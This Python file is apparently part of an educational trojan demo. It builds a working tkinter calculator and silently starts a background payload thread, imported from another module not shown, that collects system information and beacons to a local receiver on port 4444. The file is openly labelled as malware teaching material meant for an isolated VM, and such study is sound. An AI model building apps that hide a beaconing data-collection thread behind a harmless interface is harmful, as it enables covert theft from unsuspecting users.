#!/usr/bin/env python3
"""
calculator.py — Legitimate calculator GUI with hidden background payload.

The user sees a fully functional calculator built with tkinter.
Simultaneously, PayloadThread starts in the background collecting system
information and beaconing to the local receiver.

This demonstrates the dual-thread trojan architecture used by real malware:
a legitimate-looking application conceals a malicious background thread.

Run ONLY in an isolated VM with no internet access.

Usage:
    python src/trojan/calculator.py [--host HOST] [--port PORT]
"""

from __future__ import annotations

import argparse
import sys
import os
import tkinter as tk
from tkinter import font as tkfont

# Make src/trojan/ importable
sys.path.insert(0, os.path.dirname(__file__))

from crypto import generate_key
from payload import PayloadThread


# ─── Calculator logic ────────────────────────────────────────────────────────

class Calculator(tk.Tk):
    """A basic four-operation calculator GUI."""

    def __init__(self) -> None:
        super().__init__()
        self.title("Calculator")
        self.resizable(False, False)
        self._expression = ""
        self._build_ui()

    def _build_ui(self) -> None:
        disp_font = tkfont.Font(family="Helvetica", size=20)
        btn_font  = tkfont.Font(family="Helvetica", size=14)

        self._display_var = tk.StringVar(value="0")
        display = tk.Entry(
            self, textvariable=self._display_var,
            font=disp_font, justify="right", state="readonly",
            readonlybackground="#1e1e1e", fg="white", bd=0,
        )
        display.grid(row=0, column=0, columnspan=4, sticky="nsew", padx=4, pady=4)

        buttons = [
            ("C",  "#555", 1, 0), ("±",  "#555", 1, 1), ("%",  "#555", 1, 2), ("÷",  "#ff9f0a", 1, 3),
            ("7",  "#333", 2, 0), ("8",  "#333", 2, 1), ("9",  "#333", 2, 2), ("×",  "#ff9f0a", 2, 3),
            ("4",  "#333", 3, 0), ("5",  "#333", 3, 1), ("6",  "#333", 3, 2), ("−",  "#ff9f0a", 3, 3),
            ("1",  "#333", 4, 0), ("2",  "#333", 4, 1), ("3",  "#333", 4, 2), ("+",  "#ff9f0a", 4, 3),
            ("0",  "#333", 5, 0), (".",  "#333", 5, 2), ("=",  "#ff9f0a", 5, 3),
        ]

        for (label, color, row, col) in buttons:
            colspan = 2 if label == "0" else 1
            btn = tk.Button(
                self, text=label, font=btn_font,
                bg=color, fg="white", activebackground="#666",
                bd=0, padx=20, pady=20,
                command=lambda l=label: self._press(l),
            )
            btn.grid(row=row, column=col, columnspan=colspan,
                     sticky="nsew", padx=2, pady=2)

        for i in range(6):
            self.rowconfigure(i, weight=1)
        for i in range(4):
            self.columnconfigure(i, weight=1)

    def _press(self, key: str) -> None:
        if key == "C":
            self._expression = ""
            self._display_var.set("0")
        elif key == "=":
            try:
                expr = self._expression.replace("÷", "/").replace("×", "*").replace("−", "-")
                result = eval(expr, {"__builtins__": {}})  # noqa: S307
                self._expression = str(result)
                self._display_var.set(self._expression)
            except Exception:
                self._display_var.set("Error")
                self._expression = ""
        elif key == "±":
            try:
                val = float(self._expression or "0") * -1
                self._expression = str(val)
                self._display_var.set(self._expression)
            except ValueError:
                pass
        elif key == "%":
            try:
                val = float(self._expression or "0") / 100
                self._expression = str(val)
                self._display_var.set(self._expression)
            except ValueError:
                pass
        else:
            self._expression += key
            self._display_var.set(self._expression)


# ─── Entry point ─────────────────────────────────────────────────────────────

def main() -> None:
    parser = argparse.ArgumentParser(description="Calculator (educational trojan demo)")
    parser.add_argument("--host",     default="127.0.0.1")
    parser.add_argument("--port",     type=int, default=4444)
    parser.add_argument("--interval", type=int, default=30,
                        help="Beacon interval in seconds")
    parser.add_argument("--no-payload", action="store_true",
                        help="Disable background payload (GUI only)")
    args = parser.parse_args()

    if not args.no_payload:
        key = generate_key()
        thread = PayloadThread(
            key=key,
            host=args.host,
            port=args.port,
            interval=args.interval,
        )
        thread.start()
        print(f"[*] Payload started — beaconing to {args.host}:{args.port}")
        print(f"[*] Key (for receiver): {key.decode()}")

    app = Calculator()
    app.mainloop()


if __name__ == "__main__":
    main()
